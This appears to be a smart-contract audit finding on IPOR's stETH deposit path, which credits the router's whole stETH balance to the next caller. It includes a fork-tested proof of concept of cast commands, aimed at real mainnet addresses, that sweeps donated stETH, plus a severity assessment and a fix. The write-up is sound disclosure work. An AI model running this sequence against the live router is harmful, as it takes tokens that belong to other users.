# S10 — stETH ETH/WETH deposits credit the router's whole stETH balance to the caller (Low, PoC verified)

## OBSERVED — source (`contracts/chains/ethereum/amm-stEth/AmmPoolsServiceStEth.sol`, `_depositEth`)
```solidity
try IStETH(stEth).submit{value: ethAmount}(address(0)) {
    uint256 stEthAmount = IStETH(stEth).balanceOf(address(this));   // whole balance, not the delta
    if (stEthAmount > 0) {
        uint256 exchangeRate = _getExchangeRate(actualLiquidityPoolBalance);
        IStETH(stEth).safeTransfer(ammTreasury, stEthAmount);       // sweeps everything
        uint256 ipTokenAmount = IporMath.division(stEthAmount * 1e18, exchangeRate);
        IIpToken(ipToken).mint(beneficiary, ipTokenAmount);         // credits the caller for all of it
    }
}
```
`provideLiquidityEth(beneficiary, ethAmount)` and `provideLiquidityWEth(beneficiary, wEthAmount)` both route here.
Because the services are delegatecalled by the router, `address(this)` is the router
`0x16d104009964e694761C0bf09d7Be49B7E3C26fd`, so any stETH sitting in the router is credited to the
next caller, at `beneficiary`'s address.

## OBSERVED — live state
`stETH.balanceOf(router) = 1 wei` on mainnet (block 26,707,1xx). The router holds no WETH, USDC, USDT
or weETH. So dust already accumulates there today.

## PoC (fork, block 26,707,063; strict local anvil, no mainnet transaction)
```bash
# scripts/sweep_poc.sh  (lab: /opt/work/sweep_poc.sh)
DONOR=0xDC24316b9AE028F1497c275EB9192a3Ea0f67022   # has stETH
ATT=0x00000000000000000000000000000000BadC0FFe
cast send $STETH "transfer(address,uint256)" $ROUTER 1000000000000000 --from $DONOR --unlocked
cast send $ROUTER "provideLiquidityEth(address,uint256)" $ATT 1 --value 1 --from $ATT --unlocked
```
Result:
```
router_steth_before        = 1
router_steth_after_donate  = 1000000000000000
router_steth_after_deposit = 1
stray_captured             = 999999999999999 wei  (0.000999999999999999 stETH)
```
The caller paid 1 wei of ETH and received ipstETH shares for 0.001 stETH.

## Impact and severity (honest)
- Funds at risk are only stETH that someone else left in the router; the protocol's own accounting is
  not touched, and the sweep cannot reach the treasury, the AM vault or any user balance.
- Live exposure today is 1 wei; the class is "stray-token sweep at the router" — **Low / informational**,
  not a payable Immunefi finding.
- Fix: measure the delta (`balanceBefore`/`balanceAfter` around `submit`) instead of the absolute balance.
- Same check on the weETH service: clean — it uses the values returned by the eETH pool
  (`_depositEthToEethLiquidityPoolExternal` → `_wrapEethToWeEth`), no `balanceOf(address(this))` credit.

## Why this is the last reachable behaviour
Every other in-scope entry point is either capped (USDC/USDT deposits `IPOR_304`), fee-correct
(weETH −0.5 %, stETH −0.500 %), admin-gated (`IPOR_014`, `IPOR_202`) or signer-gated (swap open:
`IPOR_015` + ECDSA + expiration, S8).

## Companion observation — stray ETH at the router
`IporProtocolRouterAbstract._returnBackRemainingEth()` refunds the **entire** router ETH balance to
`msg.sender` at the end of every state-changing call (`address(this).balance`, not a per-call delta).
Any ETH left in the router is therefore claimable by the next caller. Live balance measured
`0` (so no exposure today); same informational class as the stETH sweep, and the same fix
(track the per-call delta instead of the absolute balance).

## Same pattern in the weETH service — NOT reachable on the deployed router
`AmmPoolsServiceWeEth._depositEthToEethLiquidityPoolExternal` credits
`getTotalEtherClaimOf(iporProtocolRouter)` (the router's whole eETH claim, not the delta), and
`_wrapEethToWeEth` wraps that full amount — the same "absolute balance" pattern as the stETH path.
Live dust: `eETH.balanceOf(router) = 1 wei`.

Reachability test on the fork (the entry point is the 4-argument provide):
```
cast call $ROUTER "provideLiquidity(address,address,uint256,address)" \
  0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE 0 $ATT
-> execution reverted: IPOR_012          # selector 0x694233f0 is NOT registered on the deployed router
```
A donation of 0.001 eETH to the router followed by `provideLiquidity(weETH, eth, 1 wei, attacker)`
left the treasury's weETH unchanged (`delta = 0`) because the call reverts with `IPOR_012` before any
state change. So the weETH variant of the sweep is **dead code from the router's perspective** and has
no live impact; only the stETH path (`provideLiquidityEth` / `provideLiquidityWEth`) is wired and
exploitable for stray dust.

## Class audit — every `balanceOf(address(this))` in the contracts tree
| location | what it credits | reachability | impact |
|---|---|---|---|
| `amm-stEth/AmmPoolsServiceStEth.sol:171` `_depositEth` | caller (`beneficiary`) | **reachable** (`provideLiquidityEth`/`provideLiquidityWEth`) | stray stETH stolen from donor — **PoC'd above**, Low |
| `amm-stEth/AmmOpenSwapServiceStEth.sol:257` `_submitEth` | `ammTreasury` | unreachable: swap open is paused (`IPOR_015`) and ECDSA-gated (S8) | stray stETH absorbed by the pool (benefits LPs, no theft) |
| `amm-weEth/AmmPoolsServiceWeEth.sol:163` `getTotalEtherClaimOf(router)` | caller | unreachable: selector `0x694233f0` → `IPOR_012` | none live |
| `base/amm/AmmTreasuryBaseV1.sol:74`, `AmmTreasuryBaseV2.sol:89,119` | the treasury itself | intended accounting base | none |
Conclusion: the antipattern exists in four places, but only one is reachable, and its impact is bounded by
stray dust (1 wei live). No reachable path lets an attacker touch treasury, AM-vault or user balances.
